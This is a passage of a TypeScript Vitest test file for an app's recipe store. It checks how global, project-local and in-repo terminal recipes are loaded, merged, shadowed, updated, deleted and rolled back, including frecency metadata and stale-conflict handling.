            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        projectRecipes: [],
        recipes: [
          {
            id: "global-1",
            name: "Global",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().deleteRecipe("global-1");

      expect(globalDeleteRecipeMock).toHaveBeenCalledTimes(1);
      expect(deleteRecipeMock).not.toHaveBeenCalled();

      const state = useRecipeStore.getState();
      expect(state.globalRecipes).toHaveLength(0);
      expect(state.recipes).toHaveLength(0);
    });

    it("getRecipesForWorktree includes global recipes", () => {
      useRecipeStore.setState({
        globalRecipes: [
          {
            id: "global-1",
            name: "Global",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
        ],
        projectRecipes: [
          {
            id: "project-1-recipe",
            name: "Project Wide",
            projectId: "project-1",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 2000,
          },
        ],
        recipes: [
          {
            id: "global-1",
            name: "Global",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 1000,
          },
          {
            id: "project-1-recipe",
            name: "Project Wide",
            projectId: "project-1",
            terminals: [{ type: "terminal", title: "Shell", env: {} }],
            createdAt: 2000,
          },
        ],
        currentProjectId: "project-1",
      });

      const results = useRecipeStore.getState().getRecipesForWorktree(undefined);
      expect(results).toHaveLength(2);
    });

    it("importRecipe with undefined projectId creates global recipe", async () => {
      const input = JSON.stringify({
        name: "Imported Global",
        terminals: [{ type: "terminal", command: "npm test" }],
      });

      await useRecipeStore.getState().importRecipe(undefined, input);

      expect(globalAddRecipeMock).toHaveBeenCalledTimes(1);
      expect(addRecipeMock).not.toHaveBeenCalled();

      const recipe = useRecipeStore.getState().globalRecipes[0];
      expect(recipe?.projectId).toBeUndefined();
      expect(recipe?.worktreeId).toBeUndefined();
    });

    it("global recipe creation clears worktreeId even if provided", async () => {
      await useRecipeStore
        .getState()
        .createRecipe(
          undefined,
          "Global",
          "wt-1",
          [{ type: "terminal", title: "Shell", env: {} }],
          false
        );

      const recipe = globalAddRecipeMock.mock.calls[0]?.[0];
      expect(recipe.worktreeId).toBeUndefined();
    });
  });

  describe("in-repo recipes", () => {
    it("loadRecipes de-duplicates ProjectFileStore mirrors for in-repo recipes", async () => {
      const inRepoRecipe = {
        id: "recipe-opaque-abc",
        name: "Team Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell" }],
        createdAt: 500,
      };
      const projectMirror = {
        ...inRepoRecipe,
        projectId: "project-1",
        lastUsedAt: 900,
        usageHistory: [800, 900],
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "" } }],
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectMirror], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("project-1");

      const state = useRecipeStore.getState();
      expect(state.projectRecipes).toHaveLength(1);
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.recipes).toHaveLength(1);
      expect(state.recipes[0]).toMatchObject({
        id: "recipe-opaque-abc",
        scope: "inrepo",
        projectId: "project-1",
        lastUsedAt: 900,
        usageHistory: [800, 900],
      });
      expect(state.recipes[0]?.shadowedBy).toBeUndefined();
      expect(state.recipes[0]?.terminals[0]?.env).toEqual({ TOKEN: "" });
    });

    it("resolves a shadowed recipe to the hydrated mirror, not the redacted canonical copy", async () => {
      // The git-tracked in-repo file has every env value blanked; the
      // ProjectFileStore mirror carries the real ones. Launching a shadowed row
      // has to land on the same hydrated recipe the Team row itself runs.
      const inRepoRecipe = {
        id: "recipe-team",
        name: "Work",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "" } }],
        createdAt: 500,
      };
      const mirror = {
        ...inRepoRecipe,
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "secret" } }],
      };
      const shadowedLocal = {
        id: "recipe-local",
        name: "Work",
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Stale" }],
        createdAt: 100,
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [mirror, shadowedLocal], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("project-1");

      const resolved = useRecipeStore.getState().getRecipeById("recipe-local");
      expect(resolved?.id).toBe("recipe-team");
      expect(resolved?.terminals[0]?.env).toEqual({ TOKEN: "secret" });
    });

    it("does not resolve a shadowed recipe to a same-named global recipe", async () => {
      // `recipes` is ordered global-first, so a name-only lookup over the merged
      // list would hand back the global recipe instead of the Team winner.
      const inRepoRecipe = {
        id: "recipe-team",
        name: "Work",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Team shell" }],
        createdAt: 500,
      };
      const globalRecipe = {
        id: "recipe-global",
        name: "Work",
        terminals: [{ type: "terminal" as const, title: "Global shell" }],
        createdAt: 50,
      };
      const shadowedLocal = {
        id: "recipe-local",
        name: "Work",
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Stale" }],
        createdAt: 100,
      };
      globalGetRecipesMock.mockResolvedValueOnce([globalRecipe]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [shadowedLocal], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("project-1");

      expect(useRecipeStore.getState().getRecipeById("recipe-local")?.id).toBe("recipe-team");
    });

    it("leaves a global recipe unshadowed when a project recipe shares its name (#11510)", async () => {
      // Global and project-local recipes with the same name are two independent
      // executable targets — neither overrides the other, so neither may be
      // marked shadowed. `getRecipeById` resolves `shadowedBy` by searching only
      // `inRepoRecipes`, so a shadow marker here would resolve to the wrong
      // recipe (or silently to itself). The scope label is what disambiguates.
      const globalRecipe = {
        id: "global-work",
        name: "Work",
        terminals: [{ type: "terminal" as const, title: "Global shell" }],
        createdAt: 100,
      };
      const projectRecipe = {
        id: "project-work",
        name: "Work",
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Project shell" }],
        createdAt: 200,
      };
      globalGetRecipesMock.mockResolvedValueOnce([globalRecipe]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectRecipe], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([]);

      await useRecipeStore.getState().loadRecipes("project-1");

      const state = useRecipeStore.getState();
      expect(state.recipes.map((r) => r.shadowedBy)).toEqual([undefined, undefined]);
      // Each id still resolves to its own recipe, so picking either row runs it.
      expect(state.getRecipeById("global-work")?.terminals[0]?.title).toBe("Global shell");
      expect(state.getRecipeById("project-work")?.terminals[0]?.title).toBe("Project shell");
    });

    it("loadRecipes hydrates in-repo usage metadata into inRepoRecipes so the UI shows persisted frecency (#11354)", async () => {
      const inRepoRecipe = {
        id: "recipe-opaque-abc",
        name: "Team Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell" }],
        createdAt: 500,
      };
      // The canonical read carries NO usage (stripped from the git-tracked file);
      // the mirror does.
      const projectMirror = {
        ...inRepoRecipe,
        projectId: "project-1",
        lastUsedAt: 900,
        usageHistory: [800, 900],
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectMirror], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("project-1");

      // RecipeManager renders inRepoRecipes directly, so the raw list must carry
      // the mirror's frecency after reload — otherwise team recipes read "Never
      // used" even though usage was persisted.
      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes[0]?.lastUsedAt).toBe(900);
      expect(state.inRepoRecipes[0]?.usageHistory).toEqual([800, 900]);
    });

    it("loadRecipes keeps project and in-repo recipes when the global read fails", async () => {
      const inRepoRecipe = {
        id: "recipe-opaque-abc",
        name: "Team Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell" }],
        createdAt: 500,
      };
      const projectRecipe = {
        id: "proj-recipe-1",
        name: "Proj",
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Shell" }],
        createdAt: 600,
      };
      // GlobalFileStore.getRecipes now rethrows non-ENOENT read errors; a global
      // read failure must degrade global to [] rather than clearing every store.
      globalGetRecipesMock.mockRejectedValueOnce(
        Object.assign(new Error("EACCES"), { code: "EACCES" })
      );
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectRecipe], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("project-1");

      const state = useRecipeStore.getState();
      expect(state.globalRecipes).toEqual([]);
      expect(state.projectRecipes).toHaveLength(1);
      expect(state.inRepoRecipes).toHaveLength(1);
    });

    it("updateRecipe preserves the opaque id across a rename", async () => {
      const inRepoRecipe = {
        id: "recipe-opaque-abc",
        name: "Before",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().updateRecipe("recipe-opaque-abc", { name: "After" });

      const state = useRecipeStore.getState();
      // Id is unchanged (detected as in-repo via scope, not the id prefix).
      expect(state.inRepoRecipes[0]?.id).toBe("recipe-opaque-abc");
      expect(state.inRepoRecipes[0]?.name).toBe("After");
      expect(updateInRepoRecipeMock.mock.calls[0]?.[1].id).toBe("recipe-opaque-abc");
    });

    it("loadRecipes surfaces a filename collision via a low-priority notification", async () => {
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({
        recipes: [],
        collisions: [
          {
            filename: "shared.json",
            keptId: "recipe-a",
            droppedId: "recipe-b",
            droppedName: "Shared",
          },
        ],
      });
      getInRepoRecipesMock.mockResolvedValueOnce([]);

      await useRecipeStore.getState().loadRecipes("project-1");

      expect(notifyMock).toHaveBeenCalledTimes(1);
      const payload = notifyMock.mock.calls[0]?.[0];
      expect(payload.type).toBe("warning");
      expect(payload.priority).toBe("low");
      expect(payload.title).toBe("Recipe name conflict");
    });

    it("loadRecipes does not notify when there are no collisions", async () => {
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([]);

      await useRecipeStore.getState().loadRecipes("project-1");

      expect(notifyMock).not.toHaveBeenCalled();
    });

    it("in-repo recipes take precedence over both project-local and global recipes", async () => {
      const globalRecipe = {
        id: "global-1",
        name: "Shared Recipe",
        isGlobal: true as const,
        terminals: [{ type: "terminal" as const }],
        createdAt: 50,
      };
      const projectRecipe = {
        id: "project-1",
        name: "Shared Recipe",
        projectId: "proj-1",
        terminals: [{ type: "terminal" as const }],
        createdAt: 100,
      };
      const inRepoRecipe = {
        id: "inrepo-1",
        name: "Shared Recipe",
        terminals: [{ type: "terminal" as const }],
        createdAt: 200,
      };
      globalGetRecipesMock.mockResolvedValueOnce([globalRecipe]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectRecipe], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("proj-1");

      const state = useRecipeStore.getState();
      // Global is not deduplicated, project is shadowed, in-repo wins
      expect(state.recipes).toHaveLength(3);
      expect(state.recipes.map((r) => r.id)).toEqual(["global-1", "project-1", "inrepo-1"]);
      const project = state.recipes.find((r) => r.id === "project-1");
      expect(project?.shadowedBy).toBe("Shared Recipe");
    });

    it("stripSessionOverridesFromRecipe removes shadowedBy", async () => {
      // We import the function indirectly by testing that loaded recipes never have shadowedBy
      // shadowedBy is stripped at load time via stripSessionOverridesFromRecipe
      const inRepoRecipe = {
        id: "inrepo-1",
        name: "Work",
        terminals: [{ type: "terminal" as const }],
        createdAt: 100,
      };
      const projectRecipe = {
        id: "project-1",
        name: "Work",
        projectId: "proj-1",
        terminals: [{ type: "terminal" as const }],
        createdAt: 200,
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectRecipe], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("proj-1");

      const state = useRecipeStore.getState();
      // The shadowedBy marker is only on the merged recipes list, not on source arrays
      expect(state.projectRecipes[0]?.shadowedBy).toBeUndefined();
      expect(state.inRepoRecipes[0]?.shadowedBy).toBeUndefined();
      // But the merged list has the marker
      expect(state.recipes.find((r) => r.id === "project-1")?.shadowedBy).toBe("Work");
    });

    it("project recipe with unique name is not shadowed", async () => {
      const inRepoRecipe = {
        id: "inrepo-1",
        name: "Team Only",
        terminals: [{ type: "terminal" as const }],
        createdAt: 100,
      };
      const projectRecipe = {
        id: "project-1",
        name: "My Local",
        projectId: "proj-1",
        terminals: [{ type: "terminal" as const }],
        createdAt: 200,
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [projectRecipe], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);

      await useRecipeStore.getState().loadRecipes("proj-1");

      const state = useRecipeStore.getState();
      expect(state.recipes).toHaveLength(2);
      expect(state.recipes.find((r) => r.id === "project-1")?.shadowedBy).toBeUndefined();
    });

    it("updateRecipe routes in-repo recipe to updateInRepoRecipe client", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().updateRecipe("inrepo-test", { name: "Updated Team" });

      expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
      expect(updateRecipeMock).not.toHaveBeenCalled();
      expect(globalUpdateRecipeMock).not.toHaveBeenCalled();

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes[0]?.name).toBe("Updated Team");
      expect(state.recipes[0]?.name).toBe("Updated Team");
    });

    it("persists a metadata-only in-repo update to the ProjectFileStore mirror, not the canonical file", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      await useRecipeStore
        .getState()
        .updateRecipe("inrepo-test", { lastUsedAt: 999, usageHistory: [111, 999] });

      // The canonical git-tracked .daintree/recipes/*.json file is never
      // touched by a frecency stamp (that's what metadataOnlyKeys guards).
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      expect(globalUpdateRecipeMock).not.toHaveBeenCalled();
      // The ProjectFileStore mirror IS updated so in-repo usage metadata
      // survives a reload the way project/global recipes already do (#11354).
      // The patch is exactly the usage fields — no terminals or other keys.
      expect(updateRecipeMock).toHaveBeenCalledTimes(1);
      expect(updateRecipeMock).toHaveBeenCalledWith("project-1", "inrepo-test", {
        lastUsedAt: 999,
        usageHistory: [111, 999],
      });
    });

    it("degrades gracefully when the in-repo mirror entry is not yet reconciled", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
        lastUsedAt: 100,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      // Before the first reconcile backfills the mirror, ProjectFileStore
      // .updateRecipe throws "not found". A low-stakes frecency stamp must not
      // reject its caller or roll back the optimistic in-memory update.
      updateRecipeMock.mockRejectedValueOnce(
        new Error("Recipe inrepo-test not found in project project-1")
      );

      await expect(
        useRecipeStore.getState().updateRecipe("inrepo-test", { lastUsedAt: 999 })
      ).resolves.toBe("saved");

      // The mirror write WAS attempted (and rejected) — not silently skipped.
      expect(updateRecipeMock).toHaveBeenCalledTimes(1);
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes[0]?.lastUsedAt).toBe(999);
      expect(state.recipes[0]?.lastUsedAt).toBe(999);
    });

    it("an empty in-repo update is a true no-op (no mirror write, no canonical write)", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().updateRecipe("inrepo-test", {});

      // `[].every(...)` is vacuously true, so an empty patch is metadata-only —
      // but it must not issue a spurious empty mirror IPC call.
      expect(updateRecipeMock).not.toHaveBeenCalled();
      expect(updateInRepoRecipeMock).not.toHaveBeenCalled();
      expect(globalUpdateRecipeMock).not.toHaveBeenCalled();
    });

    it("deleteRecipe routes in-repo recipe to deleteInRepoRecipe client", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      await useRecipeStore.getState().deleteRecipe("inrepo-test");

      expect(deleteInRepoRecipeMock).toHaveBeenCalledWith("project-1", "Team Recipe");
      expect(deleteRecipeMock).not.toHaveBeenCalled();
      expect(globalDeleteRecipeMock).not.toHaveBeenCalled();

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(0);
      expect(state.recipes).toHaveLength(0);
    });

    it("deleteRecipe rolls back inRepoRecipes on failure", async () => {
      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Team Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });

      deleteInRepoRecipeMock.mockRejectedValueOnce(new Error("disk error"));

      await expect(useRecipeStore.getState().deleteRecipe("inrepo-test")).rejects.toThrow(
        "disk error"
      );

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes).toHaveLength(1);
      expect(state.recipes).toHaveLength(1);
    });

    it("clears a deleted recipe's toolbar pin only after the backend confirms (#12217)", async () => {
      // Sequencing, not just outcome: cleanup beside the optimistic removal
      // would delete the user's explicit pin on a disk failure that restores
      // the recipe.
      const { useToolbarPreferencesStore } = await import("../toolbarPreferencesStore");
      const inRepoRecipe = {
        id: "inrepo-pinned",
        name: "Pinned Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
        projectId: "project-1",
      };
      const buttonId = "launcher:recipe:project-1:inrepo-pinned" as const;
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });
      useToolbarPreferencesStore.getState().setLauncherItemOnToolbar(buttonId, true);
      expect(useToolbarPreferencesStore.getState().layout.pinnedButtons[buttonId]).toBe(true);

      let releaseDelete: () => void = () => {};
      deleteInRepoRecipeMock.mockReturnValueOnce(
        new Promise<void>((resolve) => {
          releaseDelete = resolve;
        })
      );
      const pending = useRecipeStore.getState().deleteRecipe("inrepo-pinned");

      // Optimistically gone from the list, but the pin is still the user's
      // until the write lands.
      expect(useRecipeStore.getState().recipes).toHaveLength(0);
      expect(useToolbarPreferencesStore.getState().layout.pinnedButtons[buttonId]).toBe(true);

      releaseDelete();
      await pending;

      const { pinnedButtons, leftButtons, rightButtons } =
        useToolbarPreferencesStore.getState().layout;
      expect(buttonId in pinnedButtons).toBe(false);
      expect([...leftButtons, ...rightButtons]).not.toContain(buttonId);
    });

    it("keeps the toolbar pin when the delete fails and rolls back (#12217)", async () => {
      const { useToolbarPreferencesStore } = await import("../toolbarPreferencesStore");
      const inRepoRecipe = {
        id: "inrepo-kept",
        name: "Kept Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
        projectId: "project-1",
      };
      const buttonId = "launcher:recipe:project-1:inrepo-kept" as const;
      useRecipeStore.setState({
        inRepoRecipes: [inRepoRecipe],
        globalRecipes: [],
        projectRecipes: [],
        recipes: [inRepoRecipe],
        currentProjectId: "project-1",
      });
      useToolbarPreferencesStore.getState().setLauncherItemOnToolbar(buttonId, true);

      deleteInRepoRecipeMock.mockRejectedValueOnce(new Error("disk error"));
      await expect(useRecipeStore.getState().deleteRecipe("inrepo-kept")).rejects.toThrow(
        "disk error"
      );

      // The recipe came back, so its pin must still describe something real.
      expect(useRecipeStore.getState().recipes).toHaveLength(1);
      expect(useToolbarPreferencesStore.getState().layout.pinnedButtons[buttonId]).toBe(true);
    });

    it("deleteRecipe drops the ProjectFileStore mirror so no ghost row survives (#11993)", async () => {
      // The mirror shares the canonical recipe's id and carries the frecency the
      // git-tracked file deliberately omits. `mergeRecipes` only hides it while
      // the canonical row exists, so a delete that spares it renders it as an
      // ordinary project-local recipe until the next load.
      const inRepoRecipe = {
        id: "recipe-opaque-abc",
        name: "Team Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "" } }],
        createdAt: 500,
      };
      const mirror = {
        ...inRepoRecipe,
        projectId: "project-1",
        lastUsedAt: 900,
        usageHistory: [800, 900],
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "secret" } }],
      };
      const sameNameLocal = {
        id: "recipe-local",
        name: "Team Recipe",
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Local" }],
        createdAt: 100,
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [mirror, sameNameLocal], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);
      await useRecipeStore.getState().loadRecipes("project-1");

      await useRecipeStore.getState().deleteRecipe("recipe-opaque-abc");

      expect(deleteInRepoRecipeMock).toHaveBeenCalledWith("project-1", "Team Recipe");
      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes.map((r) => r.id)).not.toContain("recipe-opaque-abc");
      expect(state.projectRecipes.map((r) => r.id)).not.toContain("recipe-opaque-abc");
      expect(state.recipes.map((r) => r.id)).not.toContain("recipe-opaque-abc");
      // The same-named local recipe is a different recipe, not the mirror: it
      // survives and stops being shadowed now that the team recipe is gone.
      const survivor = state.recipes.find((r) => r.id === "recipe-local");
      expect(survivor).toBeDefined();
      expect(survivor?.shadowedBy).toBeUndefined();
      // The ghost also made a repeat delete a silent no-op; now the id is gone.
      await expect(useRecipeStore.getState().deleteRecipe("recipe-opaque-abc")).rejects.toThrow(
        /not found/
      );
    });

    it("deleteRecipe prunes the mirror optimistically and restores it on failure (#11993)", async () => {
      const inRepoRecipe = {
        id: "recipe-opaque-abc",
        name: "Team Recipe",
        scope: "inrepo" as const,
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "" } }],
        createdAt: 500,
      };
      // The blanked env is the one thing `loadRecipes` does not hydrate onto the
      // canonical copy, so it identifies which of the two restored rows the
      // rollback re-merge actually rendered.
      const mirror = {
        ...inRepoRecipe,
        projectId: "project-1",
        terminals: [{ type: "terminal" as const, title: "Shell", env: { TOKEN: "secret" } }],
      };
      globalGetRecipesMock.mockResolvedValueOnce([]);
      getRecipesMock.mockResolvedValueOnce({ recipes: [mirror], collisions: [] });
      getInRepoRecipesMock.mockResolvedValueOnce([inRepoRecipe]);
      await useRecipeStore.getState().loadRecipes("project-1");

      // Hold the IPC open so the optimistic slice can be inspected before the
      // rollback runs — a post-rejection assertion alone passes either way.
      let rejectDelete!: (error: Error) => void;
      const deleteInFlight = new Promise<void>((_resolve, reject) => {
        rejectDelete = reject;
      });
      deleteInRepoRecipeMock.mockReturnValueOnce(deleteInFlight);

      const pending = useRecipeStore.getState().deleteRecipe("recipe-opaque-abc");
      // Proves the IPC was reached synchronously, so the assertions below read
      // the optimistic slice rather than hanging if that sequencing changes.
      expect(deleteInRepoRecipeMock).toHaveBeenCalledWith("project-1", "Team Recipe");
      const optimistic = useRecipeStore.getState();
      expect(optimistic.inRepoRecipes).toHaveLength(0);
      expect(optimistic.projectRecipes).toHaveLength(0);
      expect(optimistic.recipes).toHaveLength(0);

      const settled = expect(pending).rejects.toThrow("disk error");
      rejectDelete(new Error("disk error"));
      await settled;

      const state = useRecipeStore.getState();
      expect(state.inRepoRecipes.map((r) => r.id)).toEqual(["recipe-opaque-abc"]);
      expect(state.projectRecipes.map((r) => r.id)).toEqual(["recipe-opaque-abc"]);
      // Restoring both copies must re-collapse into the single mirror-backed
      // row, not a duplicate and not the redacted canonical copy.
      expect(state.recipes).toHaveLength(1);
      expect(state.recipes[0]?.terminals[0]?.env).toEqual({ TOKEN: "secret" });
    });

    describe("RECIPE_STALE_CONFLICT handling (#9186)", () => {
      function makeConflictError(name: string) {
        // Mirror the `[AppError|<code>|<urlencoded userMessage>] <message>`
        // shape the preload injects on AppError throws so `isClientAppError`
        // recognizes the encoded prefix.
        const userMsg = encodeURIComponent(name);
        const err = new Error(
          `[AppError|RECIPE_STALE_CONFLICT|${userMsg}] Recipe '${name}' changed on disk`
        );
        err.name = "Error";
        return err;
      }

      async function importConflictStore() {
        // Loaded lazily to avoid initialization order coupling with the
        // hoisted client mocks above.
        const mod = await import("../recipeConflictStore");
        // Release rather than drop, so a failed test's awaiter doesn't hang.
        if (mod.useRecipeConflictStore.getState().pendingConflict) {
          mod.useRecipeConflictStore.getState().resolveConflict("cancel");
        }
        return mod.useRecipeConflictStore;
      }

      const inRepoRecipe = {
        id: "inrepo-test",
        name: "Conflict Recipe",
        terminals: [{ type: "terminal" as const, title: "Shell", env: {} }],
        createdAt: 500,
      };

      function seedStore() {
        useRecipeStore.setState({
          inRepoRecipes: [inRepoRecipe],
          globalRecipes: [],
          projectRecipes: [],
          recipes: [inRepoRecipe],
          currentProjectId: "project-1",
        });
      }

      it("surfaces a pending conflict on the conflict store, rolls back, and does not throw", async () => {
        seedStore();
        const store = await importConflictStore();
        updateInRepoRecipeMock.mockRejectedValueOnce(makeConflictError("Conflict Recipe"));

        const promise = useRecipeStore
          .getState()
          .updateRecipe("inrepo-test", { name: "Conflict Recipe", lastUsedAt: 1 });

        // Yield so the catch enqueues the conflict before we read it.
        await Promise.resolve();
        await Promise.resolve();
        const pending = store.getState().pendingConflict;
        expect(pending).not.toBeNull();
        expect(pending?.recipeId).toBe("inrepo-test");
        expect(pending?.recipeName).toBe("Conflict Recipe");

        // Resolve as cancel — the updateRecipe call should settle without throwing.
        store.getState().resolveConflict("cancel");
        await expect(promise).resolves.toBe("cancelled");

        // State rolled back to pre-edit snapshot.
        const state = useRecipeStore.getState();
        expect(state.inRepoRecipes[0]?.name).toBe("Conflict Recipe");
        expect(state.inRepoRecipes[0]?.lastUsedAt).toBeUndefined();
      });

      // The caller keeps the draft on "cancelled" (#15035), so the store must
      // have written nothing and left nothing of the edit behind.
      it("'cancel' reports the save as cancelled without writing, reloading or keeping the edit", async () => {
        seedStore();
        // The reconciled ProjectFileStore mirror carries the same id and must
        // be restored as well, or it surfaces the rejected edit.
        useRecipeStore.setState({ projectRecipes: [inRepoRecipe] });
        const store = await importConflictStore();
        updateInRepoRecipeMock.mockRejectedValueOnce(makeConflictError("Conflict Recipe"));

        const promise = useRecipeStore.getState().updateRecipe("inrepo-test", {
          name: "Mine",
          terminals: [{ type: "terminal", title: "Shell", command: "mine", env: {} }],
        });
        await Promise.resolve();
        await Promise.resolve();
        store.getState().resolveConflict("cancel");
        await expect(promise).resolves.toBe("cancelled");

        expect(updateInRepoRecipeMock).toHaveBeenCalledTimes(1);
        expect(getInRepoRecipesMock).not.toHaveBeenCalled();
        const state = useRecipeStore.getState();
        for (const slice of [state.inRepoRecipes, state.projectRecipes, state.recipes]) {
          expect(slice).toEqual([inRepoRecipe]);
        }
      });

      it("'reload' resolution triggers loadRecipes and does not rethrow", async () => {
        seedStore();
        const store = await importConflictStore();
        updateInRepoRecipeMock.mockRejectedValueOnce(makeConflictError("Conflict Recipe"));
        globalGetRecipesMock.mockResolvedValueOnce([]);
        getRecipesMock.mockResolvedValueOnce({ recipes: [], collisions: [] });
        getInRepoRecipesMock.mockResolvedValueOnce([{ ...inRepoRecipe, name: "Disk Version" }]);

        const promise = useRecipeStore.getState().updateRecipe("inrepo-test", { name: "Mine" });
        await Promise.resolve();
        await Promise.resolve();
        store.getState().resolveConflict("reload");
        await expect(promise).resolves.toBe("reloaded");
        // The reload is fire-and-forget; the file's version lands once it settles.
        await vi.waitFor(() =>
          expect(useRecipeStore.getState().inRepoRecipes.map((r) => r.name)).toEqual([
            "Disk Version",
          ])
        );
        expect(useRecipeStore.getState().recipes.map((r) => r.name)).toEqual(["Disk Version"]);
      });

